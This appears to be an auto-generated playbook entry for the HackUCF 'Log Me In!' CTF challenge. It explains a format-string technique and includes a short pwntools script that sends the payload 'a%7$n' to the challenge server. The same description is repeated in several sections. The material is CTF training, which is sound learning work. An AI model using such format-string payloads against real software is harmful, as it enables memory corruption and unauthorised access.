# Log Me In!

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3899C54C8C189023`
> Repository: Adamkadaban/CTFs
> Original path: 1.CTFs/HackUCF/pwn/Log Me In!/exploit.py
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/HackUCF/pwn/Log%20Me%20In!/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** 1.CTFs
**Difficulty:** 

## Description

So useful: https://www.youtube.com/watch?v=0WvrSfcdq1I&t=219s&ab_channel=LiveOverflow
apparently %x and %n and %s all show the same addresses, but just in different reps
Once you find the address you want to manipulate w/ %x, change it to %n to manipulate
        the number of characters printed before %n is the value that will be stored in the address of %x

## Concept

So useful: https://www.youtube.com/watch?v=0WvrSfcdq1I&t=219s&ab_channel=LiveOverflow
apparently %x and %n and %s all show the same addresses, but just in different reps
Once you find the address you want to manipulate w/ %x, change it to %n to manipulate
        the number of characters printed before %n is the value that will be stored in the address of %x

## Objective

Use the documented Log Me In! script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- Log Me In!
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

So useful: https://www.youtube.com/watch?v=0WvrSfcdq1I&t=219s&ab_channel=LiveOverflow
apparently %x and %n and %s all show the same addresses, but just in different reps
Once you find the address you want to manipulate w/ %x, change it to %n to manipulate
        the number of characters printed before %n is the value that will be stored in the address of %x

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Log Me In!

Run the documented Log Me In! script with challenge-specific values.

```python
#!/bin/python3
'''
So useful: https://www.youtube.com/watch?v=0WvrSfcdq1I&t=219s&ab_channel=LiveOverflow
apparently %x and %n and %s all show the same addresses, but just in different reps
Once you find the address you want to manipulate w/ %x, change it to %n to manipulate
	the number of characters printed before %n is the value that will be stored in the address of %x

'''

from pwn import *

r = remote('ctf.hackucf.org', 7006)
r.sendline('a%7$n')
r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `1.CTFs/HackUCF/pwn/Log Me In!/exploit.py`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/HackUCF/pwn/Log%20Me%20In!/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
